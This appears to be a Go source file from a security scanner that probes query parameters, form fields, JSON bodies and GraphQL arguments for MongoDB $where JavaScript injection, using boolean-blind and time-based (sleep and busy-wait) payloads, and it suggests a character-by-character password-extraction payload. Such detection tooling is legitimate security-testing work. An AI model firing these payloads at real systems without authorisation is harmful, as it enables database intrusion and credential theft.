// This file closes the NoSQL-operator-injection-via-string-value gap
// this package's own doc comment and graphqlscan/argfuzz.go's doc
// comment both name explicitly as a real, documented limitation of the
// bracket-notation technique above (TestLoginBypass/TestAPIEndpoint):
// that technique only works against a loosely-typed request-body
// PARSER that builds a nested {$op: ...} object from a bracket-shaped
// FIELD NAME -- it has no equivalent at all against a field whose
// value is always a plain string (a GraphQL String-typed argument, or
// any backend that validates/types its input before parsing it). This
// file targets a structurally DIFFERENT, MongoDB-specific bug: a
// backend that takes that plain string VALUE and concatenates it,
// unescaped, into a JS expression it hands to MongoDB's own $where
// (or mapReduce/group) server-side JavaScript evaluator -- e.g.
// `db.coll.find({$where: "this.username=='" + input + "'"})`. Once
// that happens, the string value itself becomes a real code-injection
// point, confirmed the same way classic blind SQL injection is: a
// boolean-blind TRUE/FALSE differential, with a time-based fallback
// for a target that suppresses any observable content difference.
//
// Deliberately scoped to MongoDB's own $where feature, not "NoSQL
// injection" in general -- researched against OWASP/vendor-documented
// methodology (PortSwigger Web Security Academy's own NoSQL injection
// labs; HackTricks' NoSQL injection page) plus real incidents
// (CVE-2023-28359 / HackerOne #1757676, Rocket.Chat -- a real,
// unauthenticated, time-based $where injection; GitLab Advisory
// GMS-2019-37, npm package loopback-connector-mongodb, whose own PoC
// wraps sleep() exactly like testWhereJSTimingBlind below): no other
// common NoSQL engine (CouchDB, Redis, Elasticsearch, DynamoDB)
// documents an equivalent "concatenate a request parameter into
// server-executed code" primitive reachable this same way, so this
// payload set and confirmation logic is honestly MongoDB-$where-
// specific, not a generalized cross-engine technique wearing a generic
// name.
//
// No error-based technique exists here (unlike blindsqli's three-
// technique battery): research turned up no stable, engine-distinctive
// error signature for a $where syntax error the way MySQL/PostgreSQL/
// MSSQL each have for SQL -- HackTricks' own "error-based" example only
// works when the app happens to expose a raw thrown-JS-error message
// verbatim (app-specific info disclosure, not a reliable oracle to
// build detection on). Boolean-blind and time-based are both built
// with the exact same anti-false-positive discipline blindsqli's own
// techniques use (two-round reproduction with a fresh-baseline-drift
// check for boolean; two-baseline variance floor + 3-round
// proportional-scaling confirmation for timing) -- deliberately kept as
// this package's own independent copy rather than calling into
// blindsqli directly, mirroring every other timing/boolean oracle in
// this project (see blindsqli/timebased.go's own doc comment on why
// cmdinjection/timing.go keeps an independent copy too): the payload
// SHAPES are fundamentally different (SQL vs. JS syntax), only the
// statistical confirmation discipline is shared, and sharing that as
// code would couple two independently-evolving packages together for
// no benefit.
package nosqli

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpcheck"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/rawreq"
)

const (
	whereJSMaxParamsPerURL  = 6
	whereJSMaxFieldsPerForm = 6

	whereJSSleepSeconds           = 5
	whereJSMinTimingGap           = 4 * time.Second
	whereJSScalingRatioMin        = 1.4
	whereJSThirdConfirmMultiplier = 5
	whereJSThirdConfirmRatioMin   = 2.5
	whereJSBaselineVarianceFloor  = 2 * time.Second
)

// whereJSFetcher sends one request with the injection point's value
// set to payload and returns the response, plus the raw request sent
// -- mirrors blindsqli's own identically-purposed fetcher type (kept
// as this package's own copy, not a shared/exported blindsqli type --
// see this file's own package doc comment on independent evolution).
type whereJSFetcher func(ctx context.Context, payload string) (status int, body string, rawReq string, err error)

// whereJSContext is one way the injection point's own string value
// might be embedded into the $where JS source -- deliberately just
// the two realistic string-literal-delimiter shapes (a resolver
// concatenating the value into `'...'` or `"..."`), unlike blindsqli's
// own sqlContext (which also needs a bare-numeric, unquoted shape): a
// String-typed GraphQL argument or a JSON/form string field is always
// concatenated as a STRING in the surrounding JS, never bare/unquoted
// the way a numeric SQL column's id parameter commonly is.
type whereJSContext struct {
	name string
	wrap func(original, condition string) string
}

// whereJSContexts' own payload shapes (`' && (cond) && 'x` / `" &&
// (cond) && "x`) are PortSwigger/HackTricks' own documented
// methodology, confirmed via research rather than guessed: closing the
// concatenated string literal, ANDing in the real condition, then
// reopening a dummy string literal so the surrounding JS the backend
// appends after the value (the closing `'` in `'...'+input+''`) stays
// syntactically valid.
var whereJSContexts = []whereJSContext{
	{name: "single-quoted $where string", wrap: func(original, condition string) string {
		return original + "' && (" + condition + ") && 'x"
	}},
	{name: "double-quoted $where string", wrap: func(original, condition string) string {
		return original + "\" && (" + condition + ") && \"x"
	}},
}

func whereJSNonEmptyBaseline(v string) string {
	if v == "" {
		return "bbtoolwherejsbaseline"
	}
	return v
}

func whereJSCloseEnough(a, b int) bool {
	if b == 0 {
		return a == 0
	}
	diff := a - b
	if diff < 0 {
		diff = -diff
	}
	return float64(diff) <= 0.1*float64(b)
}

// whereJSSampleIsWAFNoise is this package's own copy of blindsqli's
// identically-named, identically-motivated oracleSampleIsWAFNoise --
// confirmed live against the SAME target (raincards.xyz, 2026-10-17):
// Cloudflare blocked the "&& (0) &&" false payload with a 403
// "Attention Required" interstitial while "&& (1) &&" sailed through
// with a clean 301, which this oracle's status/length comparison read
// as a confirmed $where injection split -- reproduced on both rounds,
// since Cloudflare blocked the same payload shape consistently, not a
// one-off fluke. The backend (Webflow) has no MongoDB $where a query
// parameter could ever reach. See oracleSampleIsWAFNoise's own doc
// comment for why this is its own copy rather than a shared helper.
func whereJSSampleIsWAFNoise(baseBody, trueBody, falseBody string) bool {
	if httpcheck.LooksLikeBlockPage(baseBody) {
		return false
	}
	return httpcheck.LooksLikeBlockPage(trueBody) || httpcheck.LooksLikeBlockPage(falseBody)
}

// testWhereJSBooleanBlind tries each whereJSContext's TRUE ("1") vs
// FALSE ("0") condition, comparing status/body-length against the
// untouched original exactly like blindsqli's own boolean-blind oracle
// -- a clean split (TRUE matches baseline, FALSE doesn't, FALSE
// doesn't match TRUE either) PLUS a second, fully independent
// reproduction round with its own fresh-baseline-drift check, mirroring
// blindsqli.testInjectionPoint's identical fix (a single lucky match
// against dynamic/session content could otherwise be mistaken for a
// real oracle).
func testWhereJSBooleanBlind(ctx context.Context, f whereJSFetcher, original, label, findingURL string, onAttempt func(string)) (Finding, bool) {
	baseStatus, baseBody, _, err := f(ctx, original)
	if err != nil {
		return Finding{}, false
	}

	for _, wc := range whereJSContexts {
		if ctx.Err() != nil {
			return Finding{}, false
		}
		truePayload := wc.wrap(original, "1")
		falsePayload := wc.wrap(original, "0")

		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying boolean-blind MongoDB $where injection (%s) in %s", wc.name, label))
		}
		trueStatus, trueBody, trueRaw, err := f(ctx, truePayload)
		if err != nil {
			continue
		}
		falseStatus, falseBody, _, err := f(ctx, falsePayload)
		if err != nil {
			continue
		}
		if whereJSSampleIsWAFNoise(baseBody, trueBody, falseBody) {
			continue // the "distinct" side is a WAF/edge block page, not real content -- see whereJSSampleIsWAFNoise's own doc comment
		}
		trueMatchesBase := trueStatus == baseStatus && whereJSCloseEnough(len(trueBody), len(baseBody))
		falseMatchesBase := falseStatus == baseStatus && whereJSCloseEnough(len(falseBody), len(baseBody))
		falseMatchesTrue := falseStatus == trueStatus && whereJSCloseEnough(len(falseBody), len(trueBody))
		if !trueMatchesBase || falseMatchesBase || falseMatchesTrue {
			continue // no clean split in this context
		}

		if onAttempt != nil {
			onAttempt(fmt.Sprintf("re-testing boolean-blind MongoDB $where injection (%s) in %s to confirm (not a one-off match)", wc.name, label))
		}
		freshBaseStatus, freshBaseBody, _, err := f(ctx, original)
		if err != nil {
			continue
		}
		if freshBaseStatus != baseStatus || !whereJSCloseEnough(len(freshBaseBody), len(baseBody)) {
			continue // baseline itself drifted between rounds -- dynamic content, not a stable oracle
		}
		trueStatus2, trueBody2, _, err := f(ctx, truePayload)
		if err != nil {
			continue
		}
		falseStatus2, falseBody2, _, err := f(ctx, falsePayload)
		if err != nil {
			continue
		}
		if whereJSSampleIsWAFNoise(freshBaseBody, trueBody2, falseBody2) {
			continue // see whereJSSampleIsWAFNoise's own doc comment
		}
		trueMatchesBase2 := trueStatus2 == freshBaseStatus && whereJSCloseEnough(len(trueBody2), len(freshBaseBody))
		falseMatchesBase2 := falseStatus2 == freshBaseStatus && whereJSCloseEnough(len(falseBody2), len(freshBaseBody))
		falseMatchesTrue2 := falseStatus2 == trueStatus2 && whereJSCloseEnough(len(falseBody2), len(trueBody2))
		if !trueMatchesBase2 || falseMatchesBase2 || falseMatchesTrue2 {
			continue // didn't reproduce -- treat the first round as a fluke, not a confirmed oracle
		}

		return Finding{
			Title:    "Boolean-blind MongoDB $where (NoSQL) injection confirmed via " + label,
			Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf(
				"A boolean-blind MongoDB $where injection oracle was confirmed in %s at %s (%s): appending a true "+
					"condition (%s) produces a response matching the original request, while a false condition (%s) "+
					"produces a clearly different one (status/length), reproduced on an independent second round. "+
					"This means the backend concatenates this value, unescaped, into a JavaScript expression evaluated "+
					"by MongoDB's own $where/mapReduce/group engine (e.g. this.field=='<value>') -- a fundamentally "+
					"different bug from a missing SQL-escape: arbitrary boolean conditions, and with a vulnerable "+
					"resolver, arbitrary JavaScript, can run against the database through this parameter. Data "+
					"extraction was not attempted (this check only proves the injection point exists) -- verify "+
					"manually, e.g. with a character-by-character payload such as "+
					"admin' && this.password[0]=='a' || 'a'=='b.",
				label, findingURL, wc.name, truePayload, falsePayload),
			Evidence:   fmt.Sprintf("TRUE payload: %s | FALSE payload: %s", truePayload, falsePayload),
			URL:        findingURL,
			RawRequest: trueRaw,
		}, true
	}
	return Finding{}, false
}

// whereJSTimingCondition pairs a $where-evaluable JS expression that
// blocks for N seconds while still evaluating truthy -- two
// independent techniques, both confirmed via research (see this
// file's own package doc comment's citations): MongoDB's own server-
// side sleep(ms) global (GitLab Advisory GMS-2019-37's own real PoC
// wraps exactly this), tried first since it's cheaper/cleaner when
// available; a manual busy-wait loop as the documented real-world
// fallback for a server-side JS engine where sleep() itself has been
// disabled/removed.
type whereJSTimingCondition struct {
	name string
	cond func(seconds int) string
}

var whereJSTimingConditions = []whereJSTimingCondition{
	{"sleep()", func(s int) string { return fmt.Sprintf("(sleep(%d),true)", s*1000) }},
	{"busy-wait loop", func(s int) string {
		return fmt.Sprintf("(function(){var s=new Date().getTime();while(new Date().getTime()-s<%d){};return true;})()", s*1000)
	}},
}

// testWhereJSTimingBlind calls whereJSTimingBlindProbe with the real
// 5s/4s/2s defaults -- split out exactly like blindsqli.
// testTimingBlindSQLi/timingBlindSQLiProbe so tests can use a short
// sleep duration and small gap/variance floors instead.
func testWhereJSTimingBlind(ctx context.Context, f whereJSFetcher, original, label, findingURL string, onAttempt func(string)) (Finding, bool) {
	return whereJSTimingBlindProbe(ctx, f, original, label, findingURL, whereJSSleepSeconds, whereJSMinTimingGap, whereJSBaselineVarianceFloor, onAttempt)
}

// whereJSTimingBlindProbe mirrors blindsqli.timingBlindSQLiProbe's exact
// statistical discipline (two independent baselines with a variance
// floor, then a doubling round requiring proportional scaling, then a
// third, much-larger decisive round) -- see that function's own doc
// comment for the live false positive (a target with volatile baseline
// latency coincidentally clearing a doubling-round ratio with zero real
// delay ever executing) this guards against, kept as its own
// independent copy for the same reason this file's own package doc
// comment explains.
func whereJSTimingBlindProbe(ctx context.Context, f whereJSFetcher, original, label, findingURL string, sleepSecs int, gapFloor, varianceFloor time.Duration, onAttempt func(string)) (Finding, bool) {
	base1Start := time.Now()
	_, _, _, err := f(ctx, original)
	baseElapsed1 := time.Since(base1Start)
	if err != nil {
		return Finding{}, false
	}
	base2Start := time.Now()
	_, _, _, err = f(ctx, original)
	baseElapsed2 := time.Since(base2Start)
	if err != nil {
		return Finding{}, false
	}
	if variance := whereJSAbsDuration(baseElapsed2 - baseElapsed1); variance >= varianceFloor {
		return Finding{}, false // this target's own latency is too volatile to trust a timing oracle against reliably
	}
	baseElapsed := baseElapsed1
	if baseElapsed2 > baseElapsed {
		baseElapsed = baseElapsed2
	}

	secondSleepSecs := sleepSecs * 2
	thirdSleepSecs := sleepSecs * whereJSThirdConfirmMultiplier

	for _, wc := range whereJSContexts {
		for _, tc := range whereJSTimingConditions {
			if ctx.Err() != nil {
				return Finding{}, false
			}
			name := fmt.Sprintf("%s, %s", wc.name, tc.name)
			if onAttempt != nil {
				onAttempt(fmt.Sprintf("trying time-based blind MongoDB $where injection (%s) in %s", name, label))
			}
			payload1 := wc.wrap(original, tc.cond(sleepSecs))
			start1 := time.Now()
			_, _, rawReq1, err := f(ctx, payload1)
			elapsed1 := time.Since(start1)
			if err != nil || !whereJSIsDelayed(baseElapsed, elapsed1, gapFloor) {
				continue
			}

			payload2 := wc.wrap(original, tc.cond(secondSleepSecs))
			start2 := time.Now()
			_, _, _, err = f(ctx, payload2)
			elapsed2 := time.Since(start2)
			if err != nil || !whereJSIsDelayed(baseElapsed, elapsed2, gapFloor) {
				continue // didn't reproduce at all -- treat the first as a one-off fluke
			}

			gap1 := elapsed1 - baseElapsed
			gap2 := elapsed2 - baseElapsed
			if !whereJSScalesProportionally(gap1, gap2, whereJSScalingRatioMin) {
				continue // reproduced, but didn't scale with the requested duration -- looks like a WAF/CDN's own fixed throttle delay
			}

			payload3 := wc.wrap(original, tc.cond(thirdSleepSecs))
			start3 := time.Now()
			_, _, _, err = f(ctx, payload3)
			elapsed3 := time.Since(start3)
			if err != nil || !whereJSIsDelayed(baseElapsed, elapsed3, gapFloor) {
				continue
			}
			gap3 := elapsed3 - baseElapsed
			if !whereJSScalesProportionally(gap1, gap3, whereJSThirdConfirmRatioMin) {
				continue // doubling looked plausible, but a much larger requested delay didn't scale proportionally either
			}

			return Finding{
				Title: "Time-based blind MongoDB $where (NoSQL) injection confirmed via " + label, Severity: SeverityHigh, Exploited: true,
				Description: fmt.Sprintf("Injecting a %ds delay condition (%s) into %s made the response take ~%s "+
					"longer than baseline, doubling the requested delay to %ds made the delay scale up proportionally "+
					"to ~%s over baseline, and a third, much larger request (%ds) scaled up proportionally again to "+
					"~%s over baseline -- ruling out ordinary network/GC jitter (which wouldn't reproduce), a WAF/CDN's "+
					"own fixed throttle delay on recognized attack payloads (which would reproduce identically "+
					"regardless of the requested duration, not scale with it), AND a target whose own baseline latency "+
					"is simply volatile. The backend evaluates this value as JavaScript inside MongoDB's own $where/"+
					"mapReduce/group engine. Data extraction was not attempted -- verify manually, or re-check whether "+
					"the same parameter also confirms via the boolean-blind technique.",
					sleepSecs, name, label, gap1.Round(time.Millisecond), secondSleepSecs, gap2.Round(time.Millisecond),
					thirdSleepSecs, gap3.Round(time.Millisecond)),
				Evidence: fmt.Sprintf("baseline=%s (variance between two samples: %s), injected(delay %d)=%s (+%s), "+
					"injected(delay %d)=%s (+%s), injected(delay %d)=%s (+%s)",
					baseElapsed.Round(time.Millisecond), whereJSAbsDuration(baseElapsed2-baseElapsed1).Round(time.Millisecond),
					sleepSecs, elapsed1.Round(time.Millisecond), gap1.Round(time.Millisecond),
					secondSleepSecs, elapsed2.Round(time.Millisecond), gap2.Round(time.Millisecond),
					thirdSleepSecs, elapsed3.Round(time.Millisecond), gap3.Round(time.Millisecond)),
				URL: findingURL, RawRequest: rawReq1,
			}, true
		}
	}
	return Finding{}, false
}

func whereJSIsDelayed(baseline, candidate, gapFloor time.Duration) bool {
	return candidate-baseline >= gapFloor
}

func whereJSScalesProportionally(gap1, gap2 time.Duration, ratioMin float64) bool {
	if gap1 <= 0 {
		return false
	}
	return float64(gap2)/float64(gap1) >= ratioMin
}

func whereJSAbsDuration(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}

// testWhereJSInjectionPoint tries boolean-blind first (cheaper, no
// delay needed, and extracts more signal than a single true/false
// timing gap), then time-based as the fallback for a target that
// suppresses any observable content difference -- the same ordering
// blindsqli.testInjectionPoint uses for its own two slower techniques.
func testWhereJSInjectionPoint(ctx context.Context, f whereJSFetcher, original, label, findingURL string, onAttempt func(string)) (Finding, bool) {
	if finding, ok := testWhereJSBooleanBlind(ctx, f, original, label, findingURL, onAttempt); ok {
		return finding, true
	}
	return testWhereJSTimingBlind(ctx, f, original, label, findingURL, onAttempt)
}

// TestWhereInjectionWithFetcher drives the MongoDB $where injection
// engine above against ANY injection point reachable via a caller-
// supplied fetch function -- built for graphqlscan's own GraphQL
// argument fuzzing (see argfuzz.go's own doc comment for the gap this
// closes: GraphQL's strict typing makes this package's OWN bracket-
// notation technique, above, inapplicable to a String-typed argument,
// but a resolver that forwards that argument's VALUE unsafely into a
// $where clause is exactly as vulnerable to THIS technique as a plain
// HTTP parameter is), mirroring blindsqli.TestWithFetcher/
// ssti.TestWithFetcher/cmdinjection.TestWithFetcher's identical
// request-shape-agnostic convention.
func TestWhereInjectionWithFetcher(ctx context.Context, original, label, findingURL string, fetch func(ctx context.Context, payload string) (status int, body string, rawReq string, err error), onAttempt func(string)) (Finding, bool) {
	return testWhereJSInjectionPoint(ctx, whereJSFetcher(fetch), original, label, findingURL, onAttempt)
}

func whereJSFetchHTTP(ctx context.Context, client *http.Client, method, targetURL string, body io.Reader, contentType string) (status int, respBody string, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, body)
	if err != nil {
		return 0, "", "", err
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	rawReq = rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", rawReq, err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return 0, "", rawReq, err
	}
	return resp.StatusCode, string(raw), rawReq, nil
}

// TestWhereInjection tries every query-string parameter on pageURL and
// every non-credential field in body's forms for MongoDB $where (NoSQL)
// injection -- the plain-HTTP counterpart to
// TestWhereInjectionWithFetcher's GraphQL use, closing the identical
// documented gap for a REST form/query parameter instead of a GraphQL
// argument. client must be the host's own authenticated session client
// for an authenticated page -- mirrors blindsqli.Test's identical
// requirement (see its own doc comment for the live incident that made
// this non-optional: testing an authenticated page with an anonymous
// client makes every request land on the same login-redirect page,
// indistinguishable from "not injectable").
func TestWhereInjection(ctx context.Context, client *http.Client, pageURL, body string, onAttempt func(string)) []Finding {
	var out []Finding
	out = append(out, testWhereJSQueryParams(ctx, client, pageURL, onAttempt)...)
	for _, form := range htmlform.Parse(body) {
		out = append(out, testWhereJSForm(ctx, client, pageURL, form, onAttempt)...)
	}
	return out
}

func testWhereJSQueryParams(ctx context.Context, client *http.Client, pageURL string, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.RawQuery == "" {
		return nil
	}
	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > whereJSMaxParamsPerURL {
		names = names[:whereJSMaxParamsPerURL]
	}

	var out []Finding
	for _, name := range names {
		if ctx.Err() != nil {
			break
		}
		original := whereJSNonEmptyBaseline(vals.Get(name))
		f := func(ctx context.Context, payload string) (int, string, string, error) {
			testVals := url.Values{}
			for k, v := range vals {
				testVals[k] = v
			}
			testVals.Set(name, payload)
			testURL := *u
			testURL.RawQuery = testVals.Encode()
			return whereJSFetchHTTP(ctx, client, http.MethodGet, testURL.String(), nil, "")
		}
		if finding, ok := testWhereJSInjectionPoint(ctx, f, original, "query parameter "+name, u.String(), onAttempt); ok {
			out = append(out, finding)
		}
	}
	return out
}

func testWhereJSForm(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, onAttempt func(string)) []Finding {
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	var testableFields []string
	baseline := map[string]string{}
	realValues := map[string]string{}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" {
			continue
		}
		// A credential field never becomes the injection target and
		// never gets a synthetic bystander value -- see blindsqli.
		// testForm's identical guard and its own doc comment for the
		// real risk (repeatedly overwriting the scan's own login
		// credentials mid-scan) this avoids.
		if in.IsCredentialField() {
			baseline[in.Name] = in.Value
			realValues[in.Name] = in.Value
			continue
		}
		baseline[in.Name] = in.SyntheticValue()
		realValues[in.Name] = in.Value
		if in.Type != "hidden" {
			testableFields = append(testableFields, in.Name)
		}
	}
	if name, value, ok := form.SubmitFieldValue(); ok {
		baseline[name] = value
		realValues[name] = value
	}
	if len(testableFields) > whereJSMaxFieldsPerForm {
		testableFields = testableFields[:whereJSMaxFieldsPerForm]
	}

	var out []Finding
	for _, field := range testableFields {
		if ctx.Err() != nil {
			break
		}
		original := whereJSNonEmptyBaseline(realValues[field])
		f := func(ctx context.Context, payload string) (int, string, string, error) {
			attempt := map[string]string{}
			for k, v := range baseline {
				attempt[k] = v
			}
			attempt[field] = payload
			data := url.Values{}
			for k, v := range attempt {
				data.Set(k, v)
			}
			if method == http.MethodGet {
				return whereJSFetchHTTP(ctx, client, http.MethodGet, actionURL+"?"+data.Encode(), nil, "")
			}
			return whereJSFetchHTTP(ctx, client, method, actionURL, strings.NewReader(data.Encode()), "application/x-www-form-urlencoded")
		}
		if finding, ok := testWhereJSInjectionPoint(ctx, f, original, "field "+field, actionURL, onAttempt); ok {
			out = append(out, finding)
		}
	}
	return out
}

// TestWhereInjectionAPIEndpoint is TestWhereInjection's JSON-API-body
// counterpart, mirroring blindsqli.TestAPIEndpoint's identical
// structure/reasoning exactly (including skipping a GET-method
// endpoint's query params as redundant with the normal crawl-and-test
// loop already reaching them via Test above).
func TestWhereInjectionAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		return nil
	}
	queryNames, bodyNames, baselineQuery, baselineBody := apischema.BaselineParams(ep)
	if len(queryNames) > whereJSMaxParamsPerURL {
		queryNames = queryNames[:whereJSMaxParamsPerURL]
	}
	if len(bodyNames) > whereJSMaxFieldsPerForm {
		bodyNames = bodyNames[:whereJSMaxFieldsPerForm]
	}
	if len(queryNames) == 0 && len(bodyNames) == 0 {
		return nil
	}

	newFetcher := func(kind, name string) whereJSFetcher {
		return func(ctx context.Context, payload string) (int, string, string, error) {
			u, err := url.Parse(fullURL)
			if err != nil {
				return 0, "", "", err
			}
			if len(baselineQuery) > 0 {
				vals := url.Values{}
				for k, v := range baselineQuery {
					vals.Set(k, v)
				}
				if kind == "query" {
					vals.Set(name, payload)
				}
				u.RawQuery = vals.Encode()
			}
			var bodyReader io.Reader
			if len(baselineBody) > 0 {
				fields := make(map[string]string, len(baselineBody))
				for k, v := range baselineBody {
					fields[k] = v
				}
				if kind == "body" {
					fields[name] = payload
				}
				raw, jerr := json.Marshal(fields)
				if jerr != nil {
					return 0, "", "", jerr
				}
				bodyReader = bytes.NewReader(raw)
			}
			return whereJSFetchHTTP(ctx, client, method, u.String(), bodyReader, "application/json")
		}
	}

	var out []Finding
	for _, name := range queryNames {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testWhereJSInjectionPoint(ctx, newFetcher("query", name), baselineQuery[name], "query parameter "+name, fullURL, onAttempt); ok {
			out = append(out, finding)
		}
	}
	for _, name := range bodyNames {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testWhereJSInjectionPoint(ctx, newFetcher("body", name), baselineBody[name], "field "+name, fullURL, onAttempt); ok {
			out = append(out, finding)
		}
	}
	return out
}
